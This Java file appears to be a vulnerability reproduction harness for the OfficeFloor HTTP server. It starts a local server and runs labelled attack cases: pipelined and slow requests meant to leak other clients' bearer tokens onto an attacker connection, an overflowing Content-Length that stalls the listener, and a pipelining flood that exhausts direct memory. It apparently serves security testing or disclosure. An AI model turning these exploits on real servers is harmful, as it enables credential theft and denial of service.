import java.io.*;
import java.net.*;
import java.nio.ByteBuffer;
import java.nio.charset.StandardCharsets;
import java.util.*;
import java.util.concurrent.*;
import java.util.logging.Logger;
import javax.net.ssl.*;
import net.officefloor.frame.api.managedobject.*;
import net.officefloor.frame.api.manage.ProcessManager;
import net.officefloor.frame.api.managedobject.pool.ThreadCompletionListener;
import net.officefloor.server.*;
import net.officefloor.server.http.*;
import net.officefloor.server.http.impl.*;
import net.officefloor.server.http.parse.HttpRequestParser.HttpRequestParserMetaData;
import net.officefloor.server.ssl.*;

public class Srv {
  static byte[] BIG = new byte[100000];
  static ByteBuffer CACHED = ByteBuffer.wrap("cached-static-content".getBytes());
  static ExecutorService team = Executors.newCachedThreadPool();
  static ManagedObjectContext moc = new ManagedObjectContext() {
    public String getBoundName() { return "x"; }
    public Logger getLogger() { return Logger.getLogger("x"); }
    public <R, T extends Throwable> R run(ProcessSafeOperation<R, T> op) throws T { synchronized (this) { return op.run(); } }
  };
  static class F extends AbstractHttpServicerFactory {
    F(boolean secure) { super(new HttpServerLocationImpl(), secure, new HttpRequestParserMetaData(50, 2048, 1024 * 1024), null, null, true); }
    static void respond(ProcessAwareServerHttpConnectionManagedObject<ByteBuffer> c, boolean echo) {
      try {
        HttpResponse r = c.getResponse();
        if (echo) { InputStream in = c.getRequest().getEntity(); ByteArrayOutputStream bo = new ByteArrayOutputStream(); int b; while ((b = in.read()) != -1) bo.write(b);
          if (c.getRequest().getUri().equals("/slow600")) System.out.println("T10 server-side handler read entity: " + bo.toString("ISO-8859-1").replace("\r\n", "|"));
          r.getEntity().write(("ECHO[" + c.getRequest().getUri() + "]:").getBytes()); r.getEntity().write(bo.toByteArray()); }
        else r.getEntity().write("fast".getBytes());
        c.getServiceFlowCallback().run(null);
      } catch (Throwable ex) { ex.printStackTrace(); }
    }
    protected ProcessManager service(ProcessAwareServerHttpConnectionManagedObject<ByteBuffer> c) throws IOException {
      c.setManagedObjectContext(moc);
      String uri = c.getRequest().getUri();
      if (uri.startsWith("/slow")) { int ms = Integer.parseInt(uri.substring(5)); team.execute(() -> { try { Thread.sleep(ms); } catch (Exception e) {} respond(c, true); }); }
      else if (uri.startsWith("/async")) team.execute(() -> respond(c, false));
      else if (uri.startsWith("/echo")) respond(c, true);
      else if (uri.startsWith("/big")) { try { c.getResponse().getEntity().write(BIG); c.getServiceFlowCallback().run(null); } catch (Throwable e) { throw new IOException(e); } }
      else if (uri.startsWith("/cached")) { try { c.getResponse().getEntity().write(CACHED); c.getServiceFlowCallback().run(null); } catch (Throwable e) { throw new IOException(e); } }
      else respond(c, false);
      return null;
    }
  }
  static SocketManager start(int port, boolean secure) throws Exception {
    System.setProperty("officefloor.socket.listener.count", "1");
    ThreadCompletionListener[] cap = new ThreadCompletionListener[1];
    SocketManager m = HttpServerSocketManagedObjectSource.createSocketManager(new ThreadFactory[1], t -> cap[0] = t);
    F f = new F(secure);
    if (secure) { SslSocketServicerFactory<?> s = new SslSocketServicerFactory(OfficeFloorDefaultSslContextSource.createServerSslContext(null), f, f, team); m.bindServerSocket(port, null, null, (SocketServicerFactory) s, (RequestServicerFactory) s); }
    else m.bindServerSocket(port, null, null, f, f);
    // mimic ServiceExecutor: activate thread local pooling
    for (Runnable r : m.getRunnables()) { Thread t = new Thread(() -> { ((net.officefloor.server.stream.impl.ThreadLocalStreamBufferPool) cap[0]).activeThreadLocalPooling(); r.run(); }); t.setDaemon(true); t.setName("listener"); t.start(); }
    return m;
  }
  static Socket client(int port, boolean secure) throws Exception {
    Socket s = secure ? OfficeFloorDefaultSslContextSource.createClientSslContext(null).getSocketFactory().createSocket("localhost", port) : new Socket("localhost", port);
    s.setSoTimeout(4000); s.setTcpNoDelay(true); return s;
  }
  static String rep(char c, int n) { char[] a = new char[n]; Arrays.fill(a, c); return new String(a); }
  static String readAvail(Socket s, int waitMs) throws Exception {
    ByteArrayOutputStream bo = new ByteArrayOutputStream(); s.setSoTimeout(waitMs); byte[] b = new byte[65536];
    try { int n; while ((n = s.getInputStream().read(b)) > 0) bo.write(b, 0, n); } catch (SocketTimeoutException e) {} catch (IOException e) { bo.write(("<IOEX " + e + ">").getBytes()); }
    return bo.toString("ISO-8859-1");
  }
  static String body(String resp) { return resp.replaceAll("(?s)HTTP/1.1 200 OK\r\n.*?\r\n\r\n", "<<200>>"); }
  public static void main(String[] a) throws Exception {
    String test = a[0]; boolean secure = test.startsWith("S"); int port = 17878;
    SocketManager m = start(port, secure);
    Thread.sleep(300);
    if (test.equals("T1") ) {
      Socket c1 = client(port, false);
      StringBuilder p = new StringBuilder();
      p.append("POST /slow800 HTTP/1.1\r\nHost: x\r\nContent-Length: 100\r\n\r\n").append(rep('A', 100));
      p.append("GET /fast HTTP/1.1\r\n"); for (int i = 0; i < 5; i++) p.append("X" + i + ": ").append(rep('b', 2000)).append("\r\n"); p.append("\r\n");
      c1.getOutputStream().write(p.toString().getBytes()); c1.getOutputStream().flush();
      Thread.sleep(200);
      for (int i = 0; i < 3; i++) { Socket v = client(port, false); v.getOutputStream().write(("GET /fast HTTP/1.1\r\nAuthorization: Bearer VICTIM-SECRET-" + i + "-" + rep('Z', 300) + "\r\n\r\n").getBytes()); v.getOutputStream().flush(); readAvail(v, 100); }
      System.out.println("T1 attacker conn response: " + body(readAvail(c1, 1500)));
    } else if (test.equals("ST2")) {
      Socket c1 = client(port, true);
      c1.getOutputStream().write(("POST /slow800 HTTP/1.1\r\nHost: x\r\nContent-Length: 100\r\n\r\n" + rep('A', 100)).getBytes()); c1.getOutputStream().flush();
      Thread.sleep(200);
      for (int i = 0; i < 3; i++) { Socket v = client(port, true); v.getOutputStream().write(("GET /fast HTTP/1.1\r\nAuthorization: Bearer VICTIM-SECRET-" + i + "-" + rep('Z', 300) + "\r\n\r\n").getBytes()); v.getOutputStream().flush(); readAvail(v, 150); }
      System.out.println("ST2 response: " + body(readAvail(c1, 1500)));
    } else if (test.equals("ST3") || test.equals("T3")) {
      Socket c1 = client(port, secure);
      c1.getOutputStream().write(("POST /echo HTTP/1.1\r\nHost: x\r\nContent-Length: 100\r\n\r\n").getBytes()); c1.getOutputStream().flush();
      Thread.sleep(200);
      c1.getOutputStream().write(rep('A', 100).getBytes()); c1.getOutputStream().flush();
      System.out.println(test + " response: " + body(readAvail(c1, 1500)));
    } else if (test.equals("ST0")) {
      Socket c1 = client(port, true);
      c1.getOutputStream().write(("POST /echo HTTP/1.1\r\nHost: x\r\nContent-Length: 100\r\n\r\n" + rep('A', 100)).getBytes()); c1.getOutputStream().flush();
      System.out.println("ST0 single-record sync response: " + body(readAvail(c1, 1500)));
      c1.getOutputStream().write(("POST /slow300 HTTP/1.1\r\nHost: x\r\nContent-Length: 100\r\n\r\n" + rep('A', 100)).getBytes()); c1.getOutputStream().flush();
      System.out.println("ST0 single-record async (no other traffic) response: " + body(readAvail(c1, 1500)));
    } else if (test.equals("ST7") || test.equals("T7")) {
      Socket c1 = client(port, secure);
      c1.getOutputStream().write(("POST /echo HTTP/1.1\r\nHost: x\r\nContent-Length: 40000\r\n\r\n" + rep('A', 40000)).getBytes()); c1.getOutputStream().flush();
      String r = readAvail(c1, 2500); System.out.println(test + " 40000-byte body single write: response bytes=" + r.length() + " countA=" + r.chars().filter(ch -> ch == 'A').count());
    } else if (test.equals("T8")) {
      java.lang.management.BufferPoolMXBean direct = java.lang.management.ManagementFactory.getPlatformMXBeans(java.lang.management.BufferPoolMXBean.class).stream().filter(b -> b.getName().equals("direct")).findFirst().get();
      System.out.println("T8 direct MB before: " + direct.getMemoryUsed() / 1048576);
      Socket c1 = client(port, false); StringBuilder p = new StringBuilder(); for (int i = 0; i < 3000; i++) p.append("GET /big HTTP/1.1\r\n\r\n");
      byte[] d = p.toString().getBytes(); c1.getOutputStream().write(d); c1.getOutputStream().flush();
      Thread.sleep(4000);
      System.out.println("T8 client sent " + d.length + " bytes, read nothing; server direct MB after: " + direct.getMemoryUsed() / 1048576);
    } else if (test.equals("T9")) {
      Socket c1 = client(port, false);
      for (int i = 0; i < 3; i++) { c1.getOutputStream().write("GET /cached HTTP/1.1\r\n\r\n".getBytes()); System.out.println("T9 request " + i + ": " + readAvail(c1, 400).replace("\r\n", "|")); }
    } else if (test.equals("T10")) {
      Socket c1 = client(port, false);
      c1.getOutputStream().write(("POST /slow600 HTTP/1.1\r\nHost: x\r\nContent-Length: 60\r\n\r\n" + rep('A', 60)).getBytes()); c1.getOutputStream().flush();
      Thread.sleep(100); c1.close(); Thread.sleep(100);
      for (int i = 0; i < 3; i++) { Socket v = client(port, false); v.getOutputStream().write(("GET /fast HTTP/1.1\r\nAuthorization: Bearer VICTIM-SECRET-" + i + "-" + rep('Z', 300) + "\r\n\r\n").getBytes()); v.getOutputStream().flush(); readAvail(v, 100); }
      Thread.sleep(1000);
    } else if (test.equals("T5")) {
      Socket c1 = client(port, false);
      c1.getOutputStream().write(("POST /slow300 HTTP/1.1\r\nHost: x\r\nContent-Length: 3\r\n\r\nabc").getBytes()); c1.getOutputStream().flush(); c1.shutdownOutput();
      System.out.println("T5 half-close response: [" + body(readAvail(c1, 1500)) + "]");
    } else if (test.equals("T6")) {
      Socket c1 = client(port, false);
      c1.getOutputStream().write(("GET /async HTTP/1.1\r\nHost: x\r\n\r\nPOST /slow2000 HTTP/1.1\r\nContent-Length: 1\r\n\r\nq").getBytes()); c1.getOutputStream().flush();
      long t0 = System.currentTimeMillis(); c1.setSoTimeout(5000); int b = c1.getInputStream().read();
      System.out.println("T6 first response byte after " + (System.currentTimeMillis() - t0) + "ms (slow request takes 2000ms)");
    } else if (test.equals("T4")) {
      String head = "GET /fast HTTP/1.1\r\nContent-Length: "; int total = head.length() + 20 + 4;
      String req = head + java.math.BigInteger.ONE.shiftLeft(64).subtract(java.math.BigInteger.valueOf(total)) + "\r\n\r\n";
      Socket c0 = client(port, false); c0.getOutputStream().write("GET /fast HTTP/1.1\r\n\r\n".getBytes()); System.out.println("T4 before attack: " + body(readAvail(c0, 500)));
      Socket c1 = client(port, false); c1.getOutputStream().write(req.getBytes()); c1.getOutputStream().flush();
      Thread.sleep(1500);
      Socket c2 = client(port, false); c2.getOutputStream().write("GET /fast HTTP/1.1\r\n\r\n".getBytes());
      System.out.println("T4 after attack, other connection response: [" + body(readAvail(c2, 2000)) + "]");
      for (Thread t : Thread.getAllStackTraces().keySet()) if (t.getName().equals("listener")) { StackTraceElement[] st = t.getStackTrace(); System.out.println("listener state " + t.getState() + " at " + (st.length > 0 ? st[0] : "") + " ... " + Arrays.stream(st).filter(e -> e.getClassName().contains("AbstractHttpServicerFactory")).findFirst().orElse(null)); }
      Runtime rt = Runtime.getRuntime(); System.out.println("heap used MB " + (rt.totalMemory() - rt.freeMemory()) / 1048576);
    }
    System.exit(0);
  }
}
